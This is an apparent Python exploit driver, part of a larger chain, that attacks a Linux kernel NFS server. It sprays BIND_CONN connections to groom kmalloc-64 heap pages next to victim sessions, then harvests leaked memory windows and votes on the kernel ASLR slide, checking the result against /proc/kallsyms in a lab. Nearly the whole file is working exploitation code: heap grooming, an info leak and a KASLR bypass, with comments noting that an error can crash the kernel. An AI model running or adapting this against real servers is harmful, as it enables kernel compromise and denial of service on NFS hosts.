#!/usr/bin/env python3
"""slide_chain2.py -- dedicated zero-oracle slide hunt, per-victim conn groom,
pass-1-only ballot, correctness checked against /proc/kallsyms.

Why this file exists
--------------------
The shipped chain (zf_exploit3.Chain.slide_hunt) grooms 96 conns ONCE before
the hunt and votes with `slide_blind=True`: a window whose pass 1 sees no
kernel-range word may be accepted in the module range [.., 0xffffffffc3800000)
with 20 hits / 10x.  In fin_quill_chain_c3 two accepted windows then disagreed
(0x25c00000 pass 1 vs 0x3f200000 pass 2) and the chain aborted at P5.

slide3.py's audit says the pass-1 band alone is 349/349 on 1679 labelled
windows while the two-pass rule has 17 false accepts, all module pointers.
adjN_leakfrac.py says a *fresh* conn spray per victim makes 40-56% of the
windows pointer-bearing, versus 2/15 in the chain's one-shot groom.

This driver therefore runs ONLY p0 + the dedicated hunt, with
  * a fresh conn spray BOUND TO THE VICTIM SESSION before its prime,
  * pass 1 only (blind=False),
  * two agreeing windows,
and reports the slide plus whether it equals _text - KTEXT from kallsyms
(lab truth, never used by the decision).

usage: sudo python3 slide_chain2.py [host] [port] [victims] [conns]
"""
import json
import os
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
sys.path.insert(0, ROOT)
sys.path.insert(0, HERE)

HOST = sys.argv[1] if len(sys.argv) > 1 else "10.0.3.50"
PORT = int(sys.argv[2]) if len(sys.argv) > 2 else 2049
VICTIMS = int(sys.argv[3]) if len(sys.argv) > 3 else 64
CONNS = int(sys.argv[4]) if len(sys.argv) > 4 else 64


def truth_slide():
    """_text - KTEXT from kallsyms: lab ground truth, never fed to the vote.
    Must run BEFORE zf_exploit3 is imported: it installs an audit hook that
    forbids /proc/kallsyms (and /proc/kcore) in its own process."""
    try:
        with open("/proc/kallsyms") as fh:
            for line in fh:
                a, _t, n = line.split()[:3]
                if n == "_text":
                    va = int(a, 16)
                    # kptr_restrict=1 prints zeros: no truth, never "0 - KTEXT"
                    return (va - 0xFFFF_FFFF_8100_0000
                            if va >= 0xFFFF_FFFF_8100_0000 else None)
    except Exception:                                    # noqa: BLE001
        pass
    return None


TRUTH = truth_slide()

import fin_quill as FQ                                           # noqa: E402
import zf_exploit3 as Z                                          # noqa: E402
import chain2 as C2                                              # noqa: E402

FQ.xdr_shim(Z)


def log(msg=""):
    print(msg, flush=True)


class SlideOnly(Z.Chain):
    victims_done = 0
    conns_done = 0

    def bind_conns(self, sid, n):
        """A fresh BIND_CONN transport per conn, bound to THIS session (the
        adjN G6/G9 shape: the conns occupy kmalloc-64 pages next to the victim
        while its slots are primed)."""
        cap = Z.conn_cap(self.p.nfsd_threads, self.p.temp_conn_cap)
        made = 0
        for _ in range(n):
            if self.temp_conns >= cap:
                break
            try:
                c = Z.Transport(self.p.host, self.p.port, self.stats,
                                "slidegroom")
                self.temp_conns += 1
                st, body, _f = c.call(
                    Z.compound(b"", [Z.p32(Z.OP_BIND_CONN) + sid
                                      + Z.p32(1) + Z.p32(0)]),
                    label="bind_conn")
                ops = Z.walk(body)[1]
            except Exception:                            # noqa: BLE001
                try:
                    c.close()
                except Exception:                        # noqa: BLE001
                    pass
                self.temp_conns -= 1
                break
            if st == Z.E_OK and ops and not ops[0][1]:
                made += 1
                self.socks.append(c)
            else:
                c.close()
                self.temp_conns -= 1
        return made

    def drop_groom(self, keep_until):
        while len(self.socks) > keep_until:
            self.socks.pop().close()
            self.temp_conns -= 1

    def slide_hunt(self):
        log("[H] dedicated hunt: %d victim(s), %d conn(s)/victim, pass 1 only"
            % (self.p.slide_victims, CONNS))
        for it in range(self.p.slide_victims):
            self.gate_budget()
            base_socks, sid, made = len(self.socks), None, 0
            try:
                sid, cached, reqs = self.cn.create_session(
                    self.p.maxresp_cached, self.p.victim_slots,
                    "slide_session")
                Z.need(cached == self.p.maxresp_cached
                       and reqs >= self.p.victim_slots,
                       "slide victim %d: granted cached=%d maxreqs=%d "
                       "(need %d/%d)", it, cached, reqs,
                       self.p.maxresp_cached, self.p.victim_slots)
                made = self.bind_conns(sid, CONNS) if CONNS else 0
                ident = self.new_ident("s%02d" % it)
                Z.assert_unique_identities(self.idents + [ident])
                self.idents.append(ident)
                primed = self.prime_null(sid, self.p.victim_slots)
                succ = {i: None for i in range(self.p.victim_slots)}
                self.succm[sid] = succ
                self.pairs[sid] = []
                self.discover(sid, self.p.victim_slots, succ)
                pairs = sum(1 for t in succ.values() if t is not None)
                win = self.arm_any(sid, succ, self.p.victim_slots)
                if win is None:
                    log("[H] v%02d: no window (primed=%d pairs=%d conns=%d "
                        "marks=%d)" % (it, primed, pairs, made, self.marks))
                else:
                    s, info = Z.vote_slide(win["blob"],
                                           self.p.slide_profile, blind=False)
                    if s is None:
                        log("[H] v%02d: reject (%d words, best=%s hits=%d "
                            "second=%d)" % (it, info["n_words"], info["best"],
                                            info["best_hits"], info["second"]))
                    else:
                        self.ballot.add_dedicated(win["blob"],
                                                  "slide victim %d" % it)
                        log("[H] v%02d: ACCEPT _text=%#x (slide=%#x, hits=%d "
                            "second=%d, words=%d) [%d accepted]"
                            % (it, C2.KTEXT + s, s, info["best_hits"],
                               info["second"], info["n_words"],
                               len(self.ballot.windows)))
            finally:
                left = self.disarm_sid(sid) if sid is not None else 0
                if left:
                    log("[!] v%02d: %s arm(s) not disarmed (retried after the "
                        "hunt)" % (it, left))
                # a stale armed record makes gate_budget() renew a slot that
                # no longer exists (E_MISORDERED -> Refuse) and skips the
                # carrier keepalive: clear it per victim, as Chain.slide_hunt
                # does once at the end.
                self.armed, self.armed_at = None, None
                self.drop_groom(base_socks)
                self.victims_done += 1
                self.conns_done += made
            if len(self.ballot.windows) >= self.p.slide_agree:
                break
        self.armed, self.armed_at = None, None
        slide, info = self.ballot.vote(self.p.slide_profile, False,
                                       self.p.slide_agree)
        self.slide = slide
        log("[H] slide=%#x (%s %d/%dx, pass %s, %d accept(s)/%d window(s)) "
            "_text=%#x" % (slide, info["profile"], info["min_hits"],
                           info["ratio"], info["pass_used"], info["accepts"],
                           info["windows"], C2.KTEXT + slide))
        self.rd["phases"]["5"] = dict(slide="%#x" % slide,
                                      profile=info["profile"],
                                      pass_used=info["pass_used"],
                                      accepts=info["accepts"],
                                      windows=info["windows"],
                                      best_hits=info["best_hits"],
                                      second=info["second"],
                                      victims=self.victims_done,
                                      groom_conns=self.conns_done)
        return slide


def main():
    truth = TRUTH
    log("[*] slide_chain2 %s:%d victims=%d conns=%d ; kallsyms _text -> slide=%s"
        % (HOST, PORT, VICTIMS, CONNS,
           ("%#x" % truth) if truth is not None else "?"))
    p = Z.make_params(HOST, PORT, slide_victims=VICTIMS,
                      slide_groom_conns=0, slide_groom_filps=0,
                      slide_agree=2, slide_profile="default",
                      slide_blind=False, victim_slots=42,
                      nfsd_threads=256, temp_conn_cap=20)
    ch = SlideOnly(p)
    t0 = time.time()
    rc = 1
    try:
        ch.p0()
        ch.slide_hunt()
        rc = 0
    except (C2.Refuse, Z.C2.Refuse) as exc:
        log("[!] ABORT: %s" % (exc,))
        ch.rd["error"] = str(exc)
    except Exception as exc:                                    # noqa: BLE001
        log("[!] ERROR: %r" % (exc,))
        ch.rd["error"] = repr(exc)
    finally:
        # never leave an armed slot behind: an abandoned session is destroyed
        # later and free_svc_cred(tag garbage) is fatal.
        try:
            ch.disarm_all(quiet=True)
        except Exception:                                       # noqa: BLE001
            pass
        try:
            ch.cn.t.close()
        except Exception:                                       # noqa: BLE001
            pass
    got = ch.slide
    ok = got is not None and truth is not None and got == truth
    out = dict(truth=("%#x" % truth) if truth is not None else None,
               slide=("%#x" % got) if got is not None else None, correct=ok,
               pass_=ch.rd.get("pass_"), error=ch.rd.get("error"),
               accepts=(ch.rd.get("phases", {}).get("5") or {}).get("accepts"),
               windows=(ch.rd.get("phases", {}).get("5") or {}).get("windows"),
               victims=ch.victims_done, groom_conns=ch.conns_done,
               seconds=round(time.time() - t0, 2), rpc=ch.rd.get("rpc"))
    log("[=] %s" % json.dumps(out, sort_keys=True))
    with open("slide_chain2_out.json", "w") as fh:
        json.dump(out, fh, indent=1)
    return 0 if ok else 5


if __name__ == "__main__":
    sys.exit(main())
